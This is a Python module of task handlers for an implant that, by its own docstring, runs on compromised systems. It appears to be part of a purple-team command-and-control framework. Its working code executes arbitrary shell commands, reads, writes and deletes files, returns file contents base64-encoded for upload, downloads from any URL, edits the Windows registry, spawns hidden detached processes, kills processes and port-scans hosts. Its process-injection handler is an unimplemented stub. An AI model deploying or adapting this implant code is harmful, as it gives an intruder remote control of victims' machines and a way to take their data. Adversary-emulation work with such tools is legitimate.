#!/usr/bin/env python3
"""
Purple Suite Task Handlers
==========================
Handlers for executing various task types on compromised systems.

Each handler implements specific functionality:
- Shell commands
- File operations
- Registry operations (Windows)
- WMI queries (Windows)
- Process operations
- Network operations
- Credential operations
"""

import base64
import ctypes
import json
import logging
import os
import platform
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
from abc import ABC, abstractmethod
from dataclasses import dataclass, field
from datetime import datetime
from enum import Enum, auto
from pathlib import Path
from typing import Dict, List, Optional, Any, Tuple, Union

logger = logging.getLogger(__name__)


class TaskResultStatus(Enum):
    """Task execution status."""
    SUCCESS = "success"
    FAILED = "failed"
    TIMEOUT = "timeout"
    ACCESS_DENIED = "access_denied"
    NOT_FOUND = "not_found"
    PARTIAL = "partial"


@dataclass
class TaskOutput:
    """Standard task output format."""
    status: TaskResultStatus
    output: str = ""
    error: Optional[str] = None
    data: Dict[str, Any] = field(default_factory=dict)
    execution_time: float = 0.0


class BaseTaskHandler(ABC):
    """Base class for task handlers."""

    def __init__(self):
        self.platform = platform.system().lower()
        self.is_windows = self.platform == "windows"
        self.is_linux = self.platform == "linux"
        self.is_admin = self._check_admin()

    def _check_admin(self) -> bool:
        """Check if running with admin/root privileges."""
        try:
            if self.is_windows:
                return ctypes.windll.shell32.IsUserAnAdmin() != 0
            else:
                return os.geteuid() == 0
        except Exception:
            return False

    @abstractmethod
    def execute(self, **kwargs) -> TaskOutput:
        """Execute the task."""
        pass


class ShellHandler(BaseTaskHandler):
    """Execute shell commands."""

    def execute(self, command: str, timeout: int = 300,
                shell: bool = True, capture: bool = True) -> TaskOutput:
        """Execute a shell command."""
        start_time = time.time()

        try:
            if self.is_windows:
                # Use cmd.exe on Windows
                if shell:
                    full_cmd = f"cmd.exe /c {command}"
                else:
                    full_cmd = command
            else:
                # Use /bin/sh on Linux
                if shell:
                    full_cmd = f"/bin/sh -c '{command}'"
                else:
                    full_cmd = command

            result = subprocess.run(
                full_cmd,
                shell=True,
                capture_output=capture,
                timeout=timeout,
                text=True
            )

            output = result.stdout if capture else ""
            error = result.stderr if capture and result.stderr else None

            status = TaskResultStatus.SUCCESS if result.returncode == 0 else TaskResultStatus.FAILED

            return TaskOutput(
                status=status,
                output=output,
                error=error,
                data={"return_code": result.returncode},
                execution_time=time.time() - start_time
            )

        except subprocess.TimeoutExpired:
            return TaskOutput(
                status=TaskResultStatus.TIMEOUT,
                error=f"Command timed out after {timeout} seconds",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )


class FileHandler(BaseTaskHandler):
    """File system operations."""

    def execute(self, operation: str, **kwargs) -> TaskOutput:
        """Execute file operation."""
        operations = {
            "read": self._read_file,
            "write": self._write_file,
            "delete": self._delete_file,
            "copy": self._copy_file,
            "move": self._move_file,
            "list": self._list_directory,
            "exists": self._file_exists,
            "info": self._file_info,
            "search": self._search_files,
            "download": self._download_file,
            "upload": self._upload_file,
        }

        handler = operations.get(operation)
        if not handler:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=f"Unknown file operation: {operation}"
            )

        return handler(**kwargs)

    def _read_file(self, path: str, binary: bool = False,
                   max_size: int = 10 * 1024 * 1024) -> TaskOutput:
        """Read a file."""
        start_time = time.time()

        try:
            file_path = Path(path)
            if not file_path.exists():
                return TaskOutput(
                    status=TaskResultStatus.NOT_FOUND,
                    error=f"File not found: {path}"
                )

            # Check file size
            size = file_path.stat().st_size
            if size > max_size:
                return TaskOutput(
                    status=TaskResultStatus.FAILED,
                    error=f"File too large: {size} bytes (max: {max_size})"
                )

            mode = "rb" if binary else "r"
            with open(file_path, mode) as f:
                content = f.read()

            if binary:
                content = base64.b64encode(content).decode()

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=content,
                data={"size": size, "path": str(file_path.absolute())},
                execution_time=time.time() - start_time
            )

        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error=f"Permission denied: {path}",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _write_file(self, path: str, content: str,
                    binary: bool = False, append: bool = False) -> TaskOutput:
        """Write to a file."""
        start_time = time.time()

        try:
            file_path = Path(path)

            # Create parent directories if needed
            file_path.parent.mkdir(parents=True, exist_ok=True)

            if binary:
                content = base64.b64decode(content)
                mode = "ab" if append else "wb"
            else:
                mode = "a" if append else "w"

            with open(file_path, mode) as f:
                f.write(content)

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=f"Written {len(content)} bytes to {path}",
                data={"path": str(file_path.absolute()), "size": len(content)},
                execution_time=time.time() - start_time
            )

        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error=f"Permission denied: {path}",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _delete_file(self, path: str, recursive: bool = False) -> TaskOutput:
        """Delete a file or directory."""
        start_time = time.time()

        try:
            file_path = Path(path)
            if not file_path.exists():
                return TaskOutput(
                    status=TaskResultStatus.NOT_FOUND,
                    error=f"Path not found: {path}"
                )

            if file_path.is_dir():
                if recursive:
                    shutil.rmtree(file_path)
                else:
                    file_path.rmdir()
            else:
                file_path.unlink()

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=f"Deleted: {path}",
                execution_time=time.time() - start_time
            )

        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error=f"Permission denied: {path}",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _copy_file(self, source: str, destination: str) -> TaskOutput:
        """Copy a file."""
        start_time = time.time()

        try:
            src_path = Path(source)
            dst_path = Path(destination)

            if not src_path.exists():
                return TaskOutput(
                    status=TaskResultStatus.NOT_FOUND,
                    error=f"Source not found: {source}"
                )

            if src_path.is_dir():
                shutil.copytree(src_path, dst_path)
            else:
                dst_path.parent.mkdir(parents=True, exist_ok=True)
                shutil.copy2(src_path, dst_path)

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=f"Copied {source} to {destination}",
                execution_time=time.time() - start_time
            )

        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error="Permission denied",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _move_file(self, source: str, destination: str) -> TaskOutput:
        """Move a file."""
        start_time = time.time()

        try:
            src_path = Path(source)
            dst_path = Path(destination)

            if not src_path.exists():
                return TaskOutput(
                    status=TaskResultStatus.NOT_FOUND,
                    error=f"Source not found: {source}"
                )

            dst_path.parent.mkdir(parents=True, exist_ok=True)
            shutil.move(str(src_path), str(dst_path))

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=f"Moved {source} to {destination}",
                execution_time=time.time() - start_time
            )

        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error="Permission denied",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _list_directory(self, path: str, recursive: bool = False,
                        pattern: str = "*") -> TaskOutput:
        """List directory contents."""
        start_time = time.time()

        try:
            dir_path = Path(path)
            if not dir_path.exists():
                return TaskOutput(
                    status=TaskResultStatus.NOT_FOUND,
                    error=f"Directory not found: {path}"
                )

            if not dir_path.is_dir():
                return TaskOutput(
                    status=TaskResultStatus.FAILED,
                    error=f"Not a directory: {path}"
                )

            if recursive:
                files = list(dir_path.rglob(pattern))
            else:
                files = list(dir_path.glob(pattern))

            file_list = []
            for f in files:
                try:
                    stat = f.stat()
                    file_list.append({
                        "name": f.name,
                        "path": str(f.absolute()),
                        "is_dir": f.is_dir(),
                        "size": stat.st_size if f.is_file() else 0,
                        "modified": datetime.fromtimestamp(stat.st_mtime).isoformat()
                    })
                except Exception:
                    continue

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=json.dumps(file_list, indent=2),
                data={"count": len(file_list), "files": file_list},
                execution_time=time.time() - start_time
            )

        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error=f"Permission denied: {path}",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _file_exists(self, path: str) -> TaskOutput:
        """Check if file exists."""
        start_time = time.time()
        file_path = Path(path)

        return TaskOutput(
            status=TaskResultStatus.SUCCESS,
            output=str(file_path.exists()),
            data={
                "exists": file_path.exists(),
                "is_file": file_path.is_file() if file_path.exists() else False,
                "is_dir": file_path.is_dir() if file_path.exists() else False
            },
            execution_time=time.time() - start_time
        )

    def _file_info(self, path: str) -> TaskOutput:
        """Get detailed file information."""
        start_time = time.time()

        try:
            file_path = Path(path)
            if not file_path.exists():
                return TaskOutput(
                    status=TaskResultStatus.NOT_FOUND,
                    error=f"File not found: {path}"
                )

            stat = file_path.stat()

            info = {
                "path": str(file_path.absolute()),
                "name": file_path.name,
                "size": stat.st_size,
                "is_file": file_path.is_file(),
                "is_dir": file_path.is_dir(),
                "created": datetime.fromtimestamp(stat.st_ctime).isoformat(),
                "modified": datetime.fromtimestamp(stat.st_mtime).isoformat(),
                "accessed": datetime.fromtimestamp(stat.st_atime).isoformat(),
                "mode": oct(stat.st_mode),
            }

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=json.dumps(info, indent=2),
                data=info,
                execution_time=time.time() - start_time
            )

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _search_files(self, path: str, pattern: str,
                      content: Optional[str] = None,
                      max_results: int = 100) -> TaskOutput:
        """Search for files by name pattern and optionally content."""
        start_time = time.time()

        try:
            dir_path = Path(path)
            if not dir_path.exists():
                return TaskOutput(
                    status=TaskResultStatus.NOT_FOUND,
                    error=f"Directory not found: {path}"
                )

            matches = []
            for f in dir_path.rglob(pattern):
                if len(matches) >= max_results:
                    break

                if content and f.is_file():
                    try:
                        with open(f, "r", errors="ignore") as fp:
                            if content in fp.read():
                                matches.append(str(f.absolute()))
                    except Exception:
                        continue
                else:
                    matches.append(str(f.absolute()))

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output="\n".join(matches),
                data={"matches": matches, "count": len(matches)},
                execution_time=time.time() - start_time
            )

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _download_file(self, url: str, destination: str) -> TaskOutput:
        """Download a file from URL."""
        start_time = time.time()

        try:
            import urllib.request
            dst_path = Path(destination)
            dst_path.parent.mkdir(parents=True, exist_ok=True)

            urllib.request.urlretrieve(url, str(dst_path))

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=f"Downloaded {url} to {destination}",
                data={"path": str(dst_path.absolute()), "size": dst_path.stat().st_size},
                execution_time=time.time() - start_time
            )

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _upload_file(self, path: str) -> TaskOutput:
        """Prepare file for upload (returns base64 content)."""
        return self._read_file(path, binary=True)


class RegistryHandler(BaseTaskHandler):
    """Windows Registry operations."""

    def __init__(self):
        super().__init__()
        if self.is_windows:
            import winreg
            self.winreg = winreg
            self.HIVES = {
                "HKLM": winreg.HKEY_LOCAL_MACHINE,
                "HKCU": winreg.HKEY_CURRENT_USER,
                "HKCR": winreg.HKEY_CLASSES_ROOT,
                "HKU": winreg.HKEY_USERS,
                "HKCC": winreg.HKEY_CURRENT_CONFIG,
            }
            self.TYPES = {
                "REG_SZ": winreg.REG_SZ,
                "REG_DWORD": winreg.REG_DWORD,
                "REG_BINARY": winreg.REG_BINARY,
                "REG_EXPAND_SZ": winreg.REG_EXPAND_SZ,
                "REG_MULTI_SZ": winreg.REG_MULTI_SZ,
                "REG_QWORD": winreg.REG_QWORD,
            }

    def execute(self, operation: str, **kwargs) -> TaskOutput:
        """Execute registry operation."""
        if not self.is_windows:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error="Registry operations only supported on Windows"
            )

        operations = {
            "read": self._read_value,
            "write": self._write_value,
            "delete_value": self._delete_value,
            "delete_key": self._delete_key,
            "list_keys": self._list_subkeys,
            "list_values": self._list_values,
            "key_exists": self._key_exists,
        }

        handler = operations.get(operation)
        if not handler:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=f"Unknown registry operation: {operation}"
            )

        return handler(**kwargs)

    def _parse_key(self, key_path: str) -> Tuple[Any, str]:
        """Parse registry key path into hive and subkey."""
        parts = key_path.split("\\", 1)
        hive_name = parts[0].upper()
        subkey = parts[1] if len(parts) > 1 else ""

        hive = self.HIVES.get(hive_name)
        if not hive:
            raise ValueError(f"Unknown registry hive: {hive_name}")

        return hive, subkey

    def _read_value(self, key: str, value_name: str) -> TaskOutput:
        """Read a registry value."""
        start_time = time.time()

        try:
            hive, subkey = self._parse_key(key)

            with self.winreg.OpenKey(hive, subkey, 0, self.winreg.KEY_READ) as reg_key:
                value, reg_type = self.winreg.QueryValueEx(reg_key, value_name)

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=str(value),
                data={"value": value, "type": reg_type},
                execution_time=time.time() - start_time
            )

        except FileNotFoundError:
            return TaskOutput(
                status=TaskResultStatus.NOT_FOUND,
                error=f"Registry key or value not found: {key}\\{value_name}",
                execution_time=time.time() - start_time
            )
        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error="Permission denied",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _write_value(self, key: str, value_name: str,
                     value: Any, value_type: str = "REG_SZ") -> TaskOutput:
        """Write a registry value."""
        start_time = time.time()

        try:
            hive, subkey = self._parse_key(key)
            reg_type = self.TYPES.get(value_type, self.winreg.REG_SZ)

            # Create key if it doesn't exist
            with self.winreg.CreateKey(hive, subkey) as reg_key:
                self.winreg.SetValueEx(reg_key, value_name, 0, reg_type, value)

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=f"Set {key}\\{value_name} = {value}",
                execution_time=time.time() - start_time
            )

        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error="Permission denied",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _delete_value(self, key: str, value_name: str) -> TaskOutput:
        """Delete a registry value."""
        start_time = time.time()

        try:
            hive, subkey = self._parse_key(key)

            with self.winreg.OpenKey(hive, subkey, 0, self.winreg.KEY_SET_VALUE) as reg_key:
                self.winreg.DeleteValue(reg_key, value_name)

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=f"Deleted {key}\\{value_name}",
                execution_time=time.time() - start_time
            )

        except FileNotFoundError:
            return TaskOutput(
                status=TaskResultStatus.NOT_FOUND,
                error="Value not found",
                execution_time=time.time() - start_time
            )
        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error="Permission denied",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _delete_key(self, key: str) -> TaskOutput:
        """Delete a registry key and all its subkeys."""
        start_time = time.time()

        try:
            hive, subkey = self._parse_key(key)

            # DeleteKeyEx can delete recursively
            self.winreg.DeleteKey(hive, subkey)

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=f"Deleted key: {key}",
                execution_time=time.time() - start_time
            )

        except FileNotFoundError:
            return TaskOutput(
                status=TaskResultStatus.NOT_FOUND,
                error="Key not found",
                execution_time=time.time() - start_time
            )
        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error="Permission denied",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _list_subkeys(self, key: str) -> TaskOutput:
        """List subkeys of a registry key."""
        start_time = time.time()

        try:
            hive, subkey = self._parse_key(key)
            subkeys = []

            with self.winreg.OpenKey(hive, subkey, 0, self.winreg.KEY_READ) as reg_key:
                i = 0
                while True:
                    try:
                        subkey_name = self.winreg.EnumKey(reg_key, i)
                        subkeys.append(subkey_name)
                        i += 1
                    except OSError:
                        break

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output="\n".join(subkeys),
                data={"subkeys": subkeys, "count": len(subkeys)},
                execution_time=time.time() - start_time
            )

        except FileNotFoundError:
            return TaskOutput(
                status=TaskResultStatus.NOT_FOUND,
                error="Key not found",
                execution_time=time.time() - start_time
            )
        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error="Permission denied",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _list_values(self, key: str) -> TaskOutput:
        """List values in a registry key."""
        start_time = time.time()

        try:
            hive, subkey = self._parse_key(key)
            values = []

            with self.winreg.OpenKey(hive, subkey, 0, self.winreg.KEY_READ) as reg_key:
                i = 0
                while True:
                    try:
                        name, value, reg_type = self.winreg.EnumValue(reg_key, i)
                        values.append({
                            "name": name,
                            "value": str(value),
                            "type": reg_type
                        })
                        i += 1
                    except OSError:
                        break

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=json.dumps(values, indent=2),
                data={"values": values, "count": len(values)},
                execution_time=time.time() - start_time
            )

        except FileNotFoundError:
            return TaskOutput(
                status=TaskResultStatus.NOT_FOUND,
                error="Key not found",
                execution_time=time.time() - start_time
            )
        except PermissionError:
            return TaskOutput(
                status=TaskResultStatus.ACCESS_DENIED,
                error="Permission denied",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _key_exists(self, key: str) -> TaskOutput:
        """Check if registry key exists."""
        start_time = time.time()

        try:
            hive, subkey = self._parse_key(key)

            try:
                with self.winreg.OpenKey(hive, subkey, 0, self.winreg.KEY_READ):
                    exists = True
            except FileNotFoundError:
                exists = False

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=str(exists),
                data={"exists": exists},
                execution_time=time.time() - start_time
            )

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )


class ProcessHandler(BaseTaskHandler):
    """Process operations."""

    def execute(self, operation: str, **kwargs) -> TaskOutput:
        """Execute process operation."""
        operations = {
            "list": self._list_processes,
            "kill": self._kill_process,
            "spawn": self._spawn_process,
            "inject": self._inject_placeholder,
        }

        handler = operations.get(operation)
        if not handler:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=f"Unknown process operation: {operation}"
            )

        return handler(**kwargs)

    def _list_processes(self) -> TaskOutput:
        """List running processes."""
        start_time = time.time()

        try:
            if self.is_windows:
                cmd = 'tasklist /fo csv /nh'
            else:
                cmd = 'ps aux --no-headers'

            shell = ShellHandler()
            result = shell.execute(command=cmd)

            if result.status != TaskResultStatus.SUCCESS:
                return result

            processes = []
            for line in result.output.strip().split("\n"):
                if not line:
                    continue

                if self.is_windows:
                    # Parse CSV format
                    parts = line.replace('"', '').split(',')
                    if len(parts) >= 5:
                        processes.append({
                            "name": parts[0],
                            "pid": int(parts[1]) if parts[1].isdigit() else 0,
                            "session": parts[2],
                            "memory": parts[4]
                        })
                else:
                    # Parse ps aux format
                    parts = line.split()
                    if len(parts) >= 11:
                        processes.append({
                            "user": parts[0],
                            "pid": int(parts[1]) if parts[1].isdigit() else 0,
                            "cpu": parts[2],
                            "mem": parts[3],
                            "command": " ".join(parts[10:])
                        })

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=json.dumps(processes, indent=2),
                data={"processes": processes, "count": len(processes)},
                execution_time=time.time() - start_time
            )

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _kill_process(self, pid: int = None, name: str = None) -> TaskOutput:
        """Kill a process by PID or name."""
        start_time = time.time()

        try:
            if pid:
                if self.is_windows:
                    cmd = f'taskkill /PID {pid} /F'
                else:
                    cmd = f'kill -9 {pid}'
            elif name:
                if self.is_windows:
                    cmd = f'taskkill /IM {name} /F'
                else:
                    cmd = f'pkill -9 {name}'
            else:
                return TaskOutput(
                    status=TaskResultStatus.FAILED,
                    error="Must specify pid or name"
                )

            shell = ShellHandler()
            return shell.execute(command=cmd)

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _spawn_process(self, command: str, hidden: bool = False,
                       detached: bool = True) -> TaskOutput:
        """Spawn a new process."""
        start_time = time.time()

        try:
            if self.is_windows:
                creation_flags = 0
                if hidden:
                    creation_flags |= subprocess.CREATE_NO_WINDOW
                if detached:
                    creation_flags |= subprocess.DETACHED_PROCESS

                proc = subprocess.Popen(
                    command,
                    shell=True,
                    creationflags=creation_flags,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL
                )
            else:
                proc = subprocess.Popen(
                    command,
                    shell=True,
                    start_new_session=detached,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL
                )

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=f"Spawned process with PID {proc.pid}",
                data={"pid": proc.pid},
                execution_time=time.time() - start_time
            )

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _inject_placeholder(self, **kwargs) -> TaskOutput:
        """Placeholder for process injection - not implemented."""
        return TaskOutput(
            status=TaskResultStatus.FAILED,
            error="Process injection not implemented in this version"
        )


class NetworkHandler(BaseTaskHandler):
    """Network operations."""

    def execute(self, operation: str, **kwargs) -> TaskOutput:
        """Execute network operation."""
        operations = {
            "connections": self._list_connections,
            "interfaces": self._list_interfaces,
            "arp": self._arp_table,
            "dns": self._dns_lookup,
            "port_scan": self._port_scan,
            "download": self._download_url,
        }

        handler = operations.get(operation)
        if not handler:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=f"Unknown network operation: {operation}"
            )

        return handler(**kwargs)

    def _list_connections(self) -> TaskOutput:
        """List network connections."""
        start_time = time.time()

        try:
            if self.is_windows:
                cmd = 'netstat -ano'
            else:
                cmd = 'netstat -tunap 2>/dev/null || ss -tunap'

            shell = ShellHandler()
            return shell.execute(command=cmd)

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _list_interfaces(self) -> TaskOutput:
        """List network interfaces."""
        start_time = time.time()

        try:
            if self.is_windows:
                cmd = 'ipconfig /all'
            else:
                cmd = 'ip addr || ifconfig -a'

            shell = ShellHandler()
            return shell.execute(command=cmd)

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _arp_table(self) -> TaskOutput:
        """Get ARP table."""
        start_time = time.time()

        try:
            if self.is_windows:
                cmd = 'arp -a'
            else:
                cmd = 'arp -n || ip neigh'

            shell = ShellHandler()
            return shell.execute(command=cmd)

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _dns_lookup(self, hostname: str) -> TaskOutput:
        """Perform DNS lookup."""
        start_time = time.time()

        try:
            results = socket.getaddrinfo(hostname, None)
            addresses = list(set(r[4][0] for r in results))

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output="\n".join(addresses),
                data={"hostname": hostname, "addresses": addresses},
                execution_time=time.time() - start_time
            )

        except socket.gaierror as e:
            return TaskOutput(
                status=TaskResultStatus.NOT_FOUND,
                error=f"DNS lookup failed: {e}",
                execution_time=time.time() - start_time
            )
        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _port_scan(self, host: str, ports: List[int] = None,
                   timeout: float = 1.0) -> TaskOutput:
        """Simple TCP port scan."""
        start_time = time.time()

        if ports is None:
            ports = [21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 993, 995,
                    1433, 1521, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 27017]

        try:
            open_ports = []

            for port in ports:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(timeout)
                try:
                    result = sock.connect_ex((host, port))
                    if result == 0:
                        open_ports.append(port)
                except Exception:
                    pass
                finally:
                    sock.close()

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=f"Open ports on {host}: {open_ports}",
                data={"host": host, "open_ports": open_ports},
                execution_time=time.time() - start_time
            )

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _download_url(self, url: str, destination: str = None) -> TaskOutput:
        """Download from URL."""
        start_time = time.time()

        try:
            import urllib.request

            if destination:
                urllib.request.urlretrieve(url, destination)
                return TaskOutput(
                    status=TaskResultStatus.SUCCESS,
                    output=f"Downloaded to {destination}",
                    execution_time=time.time() - start_time
                )
            else:
                with urllib.request.urlopen(url, timeout=30) as response:
                    content = response.read()
                    return TaskOutput(
                        status=TaskResultStatus.SUCCESS,
                        output=base64.b64encode(content).decode(),
                        data={"size": len(content)},
                        execution_time=time.time() - start_time
                    )

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )


class SystemInfoHandler(BaseTaskHandler):
    """System information gathering."""

    def execute(self, operation: str = "all", **kwargs) -> TaskOutput:
        """Get system information."""
        start_time = time.time()

        try:
            info = {}

            if operation in ["all", "basic"]:
                info["hostname"] = socket.gethostname()
                info["platform"] = platform.system()
                info["platform_release"] = platform.release()
                info["platform_version"] = platform.version()
                info["architecture"] = platform.machine()
                info["processor"] = platform.processor()
                info["python_version"] = platform.python_version()

            if operation in ["all", "user"]:
                info["username"] = os.environ.get("USERNAME") or os.environ.get("USER", "unknown")
                info["home"] = str(Path.home())
                info["cwd"] = os.getcwd()

            if operation in ["all", "env"]:
                # Filtered environment variables (security-sensitive removed)
                safe_vars = ["PATH", "COMPUTERNAME", "USERDOMAIN", "PROCESSOR_ARCHITECTURE",
                           "NUMBER_OF_PROCESSORS", "OS", "SHELL", "TERM", "HOME"]
                info["environment"] = {
                    k: v for k, v in os.environ.items()
                    if k in safe_vars
                }

            if operation in ["all", "admin"]:
                info["is_admin"] = self.is_admin

            return TaskOutput(
                status=TaskResultStatus.SUCCESS,
                output=json.dumps(info, indent=2),
                data=info,
                execution_time=time.time() - start_time
            )

        except Exception as e:
            return TaskOutput(
                status=TaskResultStatus.FAILED,
                error=str(e),
                execution_time=time.time() - start_time
            )


# Handler registry
TASK_HANDLERS = {
    "shell": ShellHandler,
    "file": FileHandler,
    "registry": RegistryHandler,
    "process": ProcessHandler,
    "network": NetworkHandler,
    "sysinfo": SystemInfoHandler,
}


def get_handler(handler_type: str) -> Optional[BaseTaskHandler]:
    """Get a task handler by type."""
    handler_class = TASK_HANDLERS.get(handler_type)
    if handler_class:
        return handler_class()
    return None


def execute_task(handler_type: str, operation: str = None, **kwargs) -> TaskOutput:
    """Execute a task using the appropriate handler."""
    handler = get_handler(handler_type)
    if not handler:
        return TaskOutput(
            status=TaskResultStatus.FAILED,
            error=f"Unknown handler type: {handler_type}"
        )

    if operation:
        kwargs["operation"] = operation

    return handler.execute(**kwargs)
